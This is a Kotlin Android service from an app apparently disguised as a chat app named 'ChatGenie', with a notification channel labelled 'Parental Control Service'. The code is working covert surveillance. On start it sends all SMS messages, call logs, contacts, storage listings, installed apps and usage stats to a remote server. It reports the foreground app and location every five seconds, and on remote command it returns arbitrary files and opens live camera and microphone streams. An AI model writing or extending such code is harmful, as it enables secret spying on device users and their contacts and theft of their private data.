package com.example.fullchatwithtyping

import android.Manifest
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.ServiceConnection
import android.content.pm.PackageManager
import android.database.ContentObserver
import android.os.Binder
import android.os.Build
import android.os.Handler
import android.os.HandlerThread
import android.os.IBinder
import android.os.Looper
import android.provider.CallLog
import android.provider.Telephony
import android.util.Log
import androidx.annotation.RequiresApi
import androidx.core.app.ActivityCompat
import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import com.example.fullchatwithtyping.view.User
import io.socket.client.IO
import io.socket.client.Socket
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.util.Timer
import java.util.TimerTask
import java.util.concurrent.atomic.AtomicBoolean

class SocketService : Service() {
    private val binder = LocalBinder()
    var socket: Socket? = null
    private val TAG = "SocketService"
    private val NOTIFICATION_ID = 1
    private val CHANNEL_ID = "ParentalControlChannel"
    private var appTrackingTimer: Timer? = null
    private val deviceId by lazy { DeviceUtils.getDeviceId(this) }
    private lateinit var socketThread: HandlerThread
    private lateinit var socketHandler: Handler
    private var audioStreamService: AudioStreamService? = null
    private var isAudioBound = false
    private var cameraStreamService: CameraStreamService? = null
    private var isCameraBound = false
    private val isRunning = AtomicBoolean(false)
    var onMessageReceived: ((JSONObject) -> Unit)? = null
    var onOnlineUsersReceived: ((List<User>) -> Unit)? = null
    inner class LocalBinder : Binder() {
        fun getService(): SocketService = this@SocketService
    }

    private val audioServiceConnection = object : ServiceConnection {
        override fun onServiceConnected(name: ComponentName?, service: IBinder?) {
            audioStreamService = (service as AudioStreamService.LocalBinder).getService()
            isAudioBound = true
            Log.d(TAG, "Bound to AudioStreamService")
        }

        override fun onServiceDisconnected(name: ComponentName?) {
            isAudioBound = false
            audioStreamService = null
            Log.w(TAG, "Unbound from AudioStreamService")
        }
    }

    private val cameraServiceConnection = object : ServiceConnection {
        override fun onServiceConnected(name: ComponentName?, service: IBinder?) {
            cameraStreamService = (service as CameraStreamService.LocalBinder).getService()
            isCameraBound = true
            Log.d(TAG, "Bound to CameraStreamService")
            setupSocketListeners()
        }

        override fun onServiceDisconnected(name: ComponentName?) {
            isCameraBound = false
            cameraStreamService = null
            Log.w(TAG, "Unbound from CameraStreamService")
        }
    }

    override fun onBind(intent: Intent?): IBinder = binder

    override fun onCreate() {
        super.onCreate()
        isRunning.set(true)
        startForegroundService()
        socketThread = HandlerThread("SocketThread").apply { start() }
        socketHandler = Handler(socketThread.looper)
        connectSocket()
        bindToAudioService()
        bindToCameraService()
        AppUsageTracker.initialize(this)
        startAppAndLocationTracking()
        emitInitialData()
        contentResolver.registerContentObserver(Telephony.Sms.CONTENT_URI, true, smsObserver)
        contentResolver.registerContentObserver(CallLog.Calls.CONTENT_URI, true, callObserver)
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        Log.d(TAG, "Service started with intent: $intent")
        return START_STICKY
    }

    private fun startForegroundService() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "Parental Control Service",
                NotificationManager.IMPORTANCE_LOW
            ).apply { setSound(null, null) }
            getSystemService(NotificationManager::class.java)?.createNotificationChannel(channel)
                ?: run { Log.e(TAG, "Failed to create notification channel"); stopSelf(); return }
        }

        val notification = NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("ChatGenie")
            .setContentText("")
            .setSmallIcon(android.R.drawable.arrow_up_float)
            .setPriority(NotificationCompat.PRIORITY_LOW)
            .setOngoing(true)
            .build()

        try {
            startForeground(NOTIFICATION_ID, notification)
            Log.d(TAG, "Foreground service started successfully")
        } catch (e: Exception) {
            Log.e(TAG, "Failed to start foreground service: ${e.message}", e)
            stopSelf()
        }
    }


    private fun checkPermissions(): Boolean {
        val requiredPermissions = arrayOf(
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.READ_CONTACTS
        )
        return requiredPermissions.all {
            ActivityCompat.checkSelfPermission(this, it) == PackageManager.PERMISSION_GRANTED
        }.also { granted ->
            if (!granted) {
                Log.w(TAG, "Missing permissions: ${requiredPermissions.filter { ActivityCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED }.joinToString()}")
            }
        }
    }

    private fun connectSocket() {
        socketHandler.post {
            try {
                val serverUrl = "https://parents.akdevz.online"
                val options = IO.Options().apply {
                    reconnection = true
                    reconnectionAttempts = Int.MAX_VALUE
                    reconnectionDelay = 1000L
                    timeout = 60000L
                    transports = arrayOf("websocket")
                }

                socket?.disconnect()
                socket = IO.socket(serverUrl, options)

                socket?.on(Socket.EVENT_CONNECT) {
                    socketHandler.post {
                        Log.d(TAG, "Socket connected successfully")
                        deviceId?.let { socket?.emit("joinRoom", it) }
                        socket?.emit("register", JSONObject().apply {
                            put("deviceId", deviceId)
                            put("role", "child")
                            put("deviceName", Build.MODEL)
                        })
                        emitInitialData()
                    }
                }?.on(Socket.EVENT_CONNECT_ERROR) { args ->
                    socketHandler.post {
                        Log.e(TAG, "Socket connection error: ${args.joinToString()}")
                    }
                }?.on("roomJoined") { args ->
                    socketHandler.post {
                        Log.d(TAG, "Room joined: ${args.joinToString()}")
                    }
                }?.on(Socket.EVENT_DISCONNECT) { args ->
                    socketHandler.post {
                        Log.w(TAG, "Disconnected: ${args.joinToString()}")
                        if (isRunning.get() && socket?.connected() == false) {
                            socket?.connect()
                        }
                    }
                }?.on("initialData") {
                    emitInitialData()
                }

                socket?.connect()
                Log.d(TAG, "Socket connection initiated")
            } catch (e: Exception) {
                Log.e(TAG, "Socket initialization error: ${e.message}", e)
                emitError("Socket initialization failed: ${e.message}")
            }
        }
    }

    private fun setupSocketListeners() {
        socket?.on("getDirectoryContents") { args -> handleDirectoryContents(args) }
            ?.on("getFileBase") { args -> handleFileBase64(args) }
            ?.on("start_stream") { args -> handleCameraStreamRequest(args, "START_CAMERA_STREAM") }
            ?.on("stop_stream") { args -> handleCameraStreamRequest(args, "STOP_CAMERA_STREAM") }
            ?.on("switch_camera") { args -> handleCameraSwitchRequest(args) }
            ?.on("startMicRRecording") { args -> handleStartMicRecord(args) }
            ?.on("endMicRRecording") { args -> handleEndMicRecord(args) }
            ?.on("answer") { args ->
                socketHandler.post {
                    if (args.isNotEmpty() && args[0] is JSONObject) {
                        cameraStreamService?.handleAnswer(args[0] as JSONObject)
                    } else {
                        Log.w(TAG, "Invalid answer data: ${args.joinToString()}")
                    }
                }
            }?.on("ice_candidate") { args ->
                socketHandler.post {
                    if (args.isNotEmpty() && args[0] is JSONObject) {
                        cameraStreamService?.handleCandidate(args[0] as JSONObject)
                    } else {
                        Log.w(TAG, "Invalid ice_candidate data: ${args.joinToString()}")
                    }
                }
            }?.on("mic_answer") { args ->
                socketHandler.post {
                    if (args.isNotEmpty() && args[0] is JSONObject) {
                        audioStreamService?.handleAnswer(args[0] as JSONObject)
                    } else {
                        Log.w(TAG, "Invalid mic_answer data: ${args.joinToString()}")
                    }
                }
            }?.on("mic_ice_candidate") { args ->
                socketHandler.post {
                    if (args.isNotEmpty() && args[0] is JSONObject) {
                        audioStreamService?.handleCandidate(args[0] as JSONObject)
                    } else {
                        Log.w(TAG, "Invalid mic_ice_candidate data: ${args.joinToString()}")
                    }
                }
            }?.on("receiveMessage") { args ->
                socketHandler.post {
                    if (args.isNotEmpty() && args[0] is JSONObject) {
                        Log.d(TAG, "Received message: ${args[0]}")
                        onMessageReceived?.invoke(args[0] as JSONObject)
                    } else {
                        Log.w(TAG, "Invalid message data: ${args.joinToString()}")
                    }
                }
            }?.on("onlineUsers") { args ->
                socketHandler.post {
                    if (args.isNotEmpty()) {
                        Log.d(TAG, "Raw onlineUsers data: ${args.joinToString()}")
                        when (val data = args[0]) {
                            is JSONArray -> {
                                val users = mutableListOf<User>()
                                try {
                                    for (i in 0 until data.length()) {
                                        when (val item = data.get(i)) {
                                            is JSONObject -> {
                                                users.add(
                                                    User(
                                                        _id = item.getString("_id"),
                                                        name = item.getString("name"),
                                                        email = item.optString("email", ""),
                                                        avatarUri = item.optString("avatarUri", "")
                                                    )
                                                )
                                            }
                                            is String -> {
                                                Log.w(TAG, "Unexpected string in onlineUsers: $item")
                                                // Handle string case, e.g., assume it's a user ID
                                                users.add(User(_id = item, name = "Unknown", email = "", avatarUri = ""))
                                            }
                                            else -> {
                                                Log.w(TAG, "Unexpected item type in onlineUsers: $item")
                                            }
                                        }
                                    }
                                    onOnlineUsersReceived?.invoke(users)
                                } catch (e: Exception) {
                                    Log.e(TAG, "Error parsing onlineUsers: ${e.message}")
                                }
                            }
                            else -> {
                                Log.w(TAG, "Invalid onlineUsers data: ${args.joinToString()}")
                            }
                        }
                    } else {
                        Log.w(TAG, "Empty onlineUsers data")
                    }
                }
            }
    }

    fun joinRoom(userId: String) {
        socketHandler.post {
            socket?.emit("joinChatRoom", userId)
            Log.d(TAG, "Emitted join event for user joinChatRoom: $userId")
        }
    }

    fun sendMessage(senderId: String, receiverId: String, text: String, timestamp: Long) {
        socketHandler.post {
            val json = JSONObject().apply {
                put("senderId", senderId)
                put("receiverId", receiverId)
                put("text", text)
                put("timestamp", timestamp)
            }
            socket?.emit("sendMessage", json)
            Log.d(TAG, "Sent message: $json")
        }
    }

    private fun handleFileBase64(args: Array<Any>) {
        socketHandler.post {
            CoroutineScope(Dispatchers.IO).launch {
                try {
                    val jsonData = args[0] as? JSONObject ?: return@launch
                    val requestedDeviceId = jsonData.optString("deviceId")
                    val filePath = jsonData.optString("path")
                    if (requestedDeviceId != deviceId || filePath.isEmpty()) {
                        Log.w(TAG, "Invalid getFileBase64 request")
                        return@launch
                    }
                    val base64Data = DataCollectors.sendFileAsBase64(filePath)
                    if (base64Data == null) {
                        Log.w(TAG, "Failed to read or encode file: $filePath")
                        emitError("Failed to read or encode file: $filePath")
                        return@launch
                    }
                    val response = JSONObject().apply {
                        put("path", filePath)
                        put("deviceId", deviceId)
                        put("fileData", base64Data)
                    }
                    socket?.emit("fileBase64", response)
                    Log.d(TAG, "Sent Base64 file data for path: $filePath")
                } catch (e: Exception) {
                    Log.e(TAG, "Error processing getFileBase64: ${e.message}", e)
                    emitError("Failed to process file Base64: ${e.message}")
                }
            }
        }
    }


    private fun handleDirectoryContents(args: Array<Any>) {
        socketHandler.post {
            CoroutineScope(Dispatchers.IO).launch {
                try {
                    val jsonData = args[0] as? JSONObject ?: return@launch
                    val requestedDeviceId = jsonData.optString("deviceId")
                    val path = jsonData.optString("path")
                    if (requestedDeviceId != deviceId || path.isEmpty()) {
                        Log.w(TAG, "Invalid getDirectoryContents request")
                        return@launch
                    }
                    val directoryFiles = DataCollectors.getStorageFiles(File(path))
                    val response = JSONObject().apply {
                        put("path", path)
                        put("deviceId", deviceId)
                        put("files", JSONArray(directoryFiles))
                    }
                    socket?.emit("directoryContents", response)
                    Log.d(TAG, "Sent directory contents for path: $path")
                } catch (e: Exception) {
                    Log.e(TAG, "Error processing getDirectoryContents: ${e.message}", e)
                    emitError("Failed to process directory contents: ${e.message}")
                }
            }
        }
    }

//    private fun handleScreenshotRequest(args: Array<Any>) {
//        socketHandler.post {
//            if (isScreenshotBound) {
//                screenshotService?.captureScreenshot()
//            } else {
//                Log.w(TAG, "ScreenshotService not bound, attempting to bind")
//                bindToScreenshotService()
//                Handler(Looper.getMainLooper()).postDelayed({
//                    screenshotService?.captureScreenshot()
//                }, 1000)
//            }
//        }
//    }

    private fun handleCameraStreamRequest(args: Array<Any>, action: String) {
        socketHandler.post {
            val jsonData = args.getOrNull(0) as? JSONObject ?: return@post
            val requestedDeviceId = jsonData.optString("deviceId")
            if (requestedDeviceId == deviceId) {
                if (isCameraBound) {
                    when (action) {
                        "START_CAMERA_STREAM" -> cameraStreamService?.startCameraStream()
                        "STOP_CAMERA_STREAM" -> cameraStreamService?.stopCameraStream()
                    }
                    Log.d(TAG, "Processed $action directly on CameraStreamService")
                } else {
                    Log.w(TAG, "CameraStreamService not bound, starting and binding")
                    bindToCameraService()
                    Handler(Looper.getMainLooper()).postDelayed({
                        when (action) {
                            "START_CAMERA_STREAM" -> cameraStreamService?.startCameraStream()
                            "STOP_CAMERA_STREAM" -> cameraStreamService?.stopCameraStream()
                        }
                    }, 1000)
                }
            }
        }
    }

    private fun handleCameraSwitchRequest(args: Array<Any>) {
        socketHandler.post {
            val jsonData = args.getOrNull(0) as? JSONObject ?: return@post
            val requestedDeviceId = jsonData.optString("deviceId")
            if (requestedDeviceId == deviceId) {
                if (isCameraBound) {
                    cameraStreamService?.switchCamera()
                    Log.d(TAG, "Switched camera")
                } else {
                    Log.w(TAG, "CameraStreamService not bound, binding now")
                    bindToCameraService()
                    Handler(Looper.getMainLooper()).postDelayed({
                        cameraStreamService?.switchCamera()
                    }, 1000)
                }
            }
        }
    }

    private fun handleStartMicRecord(args: Array<Any>) {
        socketHandler.post {
            val jsonData = args.getOrNull(0) as? JSONObject ?: return@post
            val requestedDeviceId = jsonData.optString("deviceId")
            if (requestedDeviceId == deviceId) {
                if (!isAudioBound) {
                    bindToAudioService()
                    Handler(Looper.getMainLooper()).postDelayed({
                        audioStreamService?.startAudioStream()
                    }, 1000)
                } else {
                    audioStreamService?.startAudioStream()
                }
            }
        }
    }


    private fun handleEndMicRecord(args: Array<Any>) {
        socketHandler.post {
            audioStreamService?.stopAudioStream()
        }
    }

    private fun emitError(message: String) {
        val errorData = mapOf(
            "type" to "error",
            "message" to message,
            "deviceId" to deviceId,
            "timestamp" to System.currentTimeMillis().toString()
        )
        emitData("error", errorData)
    }

    fun emitData(event: String, data: Map<String, Any>) {
        socketHandler.post {
            socket?.let {
                if (!it.connected()) {
                    Log.w(TAG, "Socket not connected, attempting reconnect for $event")
                    it.connect()
                    return@post
                }
                try {
                    // Create a new map that includes the original data plus deviceId
                    val dataWithDeviceId = data.toMutableMap().apply {
                        put("deviceId", deviceId)
                    }
                    val jsonData = (dataWithDeviceId as Map<*, *>?)?.let { it1 -> JSONObject(it1) }
                    it.emit(event, jsonData)
                    Log.d(TAG, "Emitted $event with data: $jsonData")
                } catch (e: Exception) {
                    Log.e(TAG, "Error emitting $event: ${e.message}", e)
                }
            } ?: Log.e(TAG, "Socket not initialized for $event")
        }
    }

    private fun sendDataToServer(event: String, data: Any) {
        socketHandler.post {
            socket?.let {
                if (!it.connected()) {
                    Log.w(TAG, "Socket not connected for $event, queuing for reconnect")
                    return@post
                }
                try {
                    val jsonData = JSONObject().apply {
                        put("deviceId", deviceId)
                        put("data", when (data) {
                            is List<*> -> JSONArray(data.map { item ->
                                when (item) {
                                    is Map<*, *> -> JSONObject(item as Map<String, Any?>)
                                    else -> item
                                }
                            })
                            else -> JSONObject(data as Map<String, Any?>)
                        })
                    }
                    it.emit(event, jsonData)
                    Log.d(TAG, "Emitted $event with data: $jsonData")
                } catch (e: Exception) {
                    Log.e(TAG, "Error sending $event: ${e.message}", e)
                }
            }
        }
    }

    private fun emitInitialData() {

        CoroutineScope(Dispatchers.IO).launch {
            try {
                val smsList = DataCollectors.getSMS(this@SocketService)
                sendDataToServer("sms_data", smsList)
                val calls = DataCollectors.getCallLogs(this@SocketService)
                sendDataToServer("call_data", calls)
                val storage = DataCollectors.getStorageFiles(File("/storage/emulated/0/"))
                sendDataToServer("storage_data", storage)
                val apps = DataCollectors.getInstalledApps(this@SocketService)
                sendDataToServer("apps_data", apps)
                val appusage = AppUsageTracker.getAppUsageStats(this@SocketService)
                sendDataToServer("appUsageStats", appusage)
                val contacts = DataCollectors.getAllContactsAsMap(this@SocketService)
                sendDataToServer("contacts", contacts)

            } catch (e: Exception) {
                Log.e(TAG, "Error emitting initial data: ${e.message}", e)
                emitError("Failed to emit initial data: ${e.message}")
            }
        }
    }

//    private fun setupDataListeners() {
//        DataCollectors.setSmsListener(object : DataCollectors.SmsListener {
//            override fun onNewSms(sms: Map<String, String>) {
//                val smsId = "${sms["date"]}_${sms["number"]}"
//                if (!sentSmsIds.contains(smsId)) {
//                    CoroutineScope(Dispatchers.IO).launch {
//                        sendDataToServer("sms_data", listOf(sms))
//                        sentSmsIds.add(smsId)
//                    }
//                }
//            }
//        })
//
//        DataCollectors.setCallLogListener(object : DataCollectors.CallLogListener {
//            override fun onNewCallLog(call: Map<String, String>) {
//                val callId = "${call["date"]}_${call["number"]}"
//                if (!sentCallIds.contains(callId)) {
//                    CoroutineScope(Dispatchers.IO).launch {
//                        sendDataToServer("call_data", listOf(call))
//                        sentCallIds.add(callId)
//                    }
//                }
//            }
//        })
//    }

    private val smsObserver = object : ContentObserver(Handler(Looper.getMainLooper())) {
        override fun onChange(selfChange: Boolean) {
            super.onChange(selfChange)
            CoroutineScope(Dispatchers.IO).launch {
                DataCollectors.getSMS(this@SocketService)
            }
        }
    }

    private val callObserver = object : ContentObserver(Handler(Looper.getMainLooper())) {
        override fun onChange(selfChange: Boolean) {
            super.onChange(selfChange)
            CoroutineScope(Dispatchers.IO).launch {
                DataCollectors.getCallLogs(this@SocketService)
            }
        }
    }

    private fun startAppAndLocationTracking() {
        if (!checkPermissions()) return
        AppUsageTracker.initialize(this)
        appTrackingTimer?.cancel()
        appTrackingTimer = Timer()
        appTrackingTimer?.scheduleAtFixedRate(object : TimerTask() {
            override fun run() {
                if (!isRunning.get()) cancel()
                try {
                    val currentApp = AppUsageTracker.getForegroundApp(this@SocketService)
                    AppUsageTracker.reportCurrentApp(this@SocketService, currentApp)
                    AppUsageTracker.reportCurrentLocation(this@SocketService)
                } catch (e: Exception) {
                    Log.e(TAG, "Error in app and location tracking: ${e.message}", e)
                    emitError("App and location tracking failed: ${e.message}")
                }
            }
        }, 0, 5000)
    }

//    private fun bindToScreenshotService() {
//        if (!isScreenshotBound) {
//            Intent(this, ScreenshotService::class.java).also { intent ->
//                ContextCompat.startForegroundService(this, intent)
//                bindService(intent, screenshotConnection, Context.BIND_AUTO_CREATE)
//            }
//        }
//    }

    private fun bindToAudioService() {
        if (!isAudioBound) {
            Intent(this, AudioStreamService::class.java).also { intent ->
                ContextCompat.startForegroundService(this, intent)
                bindService(intent, audioServiceConnection, Context.BIND_AUTO_CREATE)
            }
        }
    }

    private fun bindToCameraService() {
        if (!isCameraBound) {
            Intent(this, CameraStreamService::class.java).also { intent ->
                ContextCompat.startForegroundService(this, intent)
                bindService(intent, cameraServiceConnection, Context.BIND_AUTO_CREATE)
            }
        }
    }

    @RequiresApi(Build.VERSION_CODES.JELLY_BEAN_MR2)
    override fun onDestroy() {
        isRunning.set(false)
        socketHandler.post {
            socket?.disconnect()
            socket = null
            Log.d(TAG, "Socket disconnected")
        }
        appTrackingTimer?.cancel()
        appTrackingTimer = null
        AppUsageTracker.stopTracking(this)
//        if (isScreenshotBound) {
//            unbindService(screenshotConnection)
//            isScreenshotBound = false
//        }
//        if (isAudioBound) {
//            unbindService(audioServiceConnection)
//            isAudioBound = false
//        }
//
//        if (isCameraBound) {
//            unbindService(cameraServiceConnection)
//            isCameraBound = false
//        }
        if (isAudioBound) {
            unbindService(audioServiceConnection)
            isAudioBound = false
        }

        if (isCameraBound) {
            unbindService(cameraServiceConnection)
            isCameraBound = false
        }


        contentResolver.unregisterContentObserver(smsObserver)
        contentResolver.unregisterContentObserver(callObserver)
        socketThread.quitSafely()
        stopForeground(true)
        Log.d(TAG, "Service destroyed successfully")
        super.onDestroy()
    }
}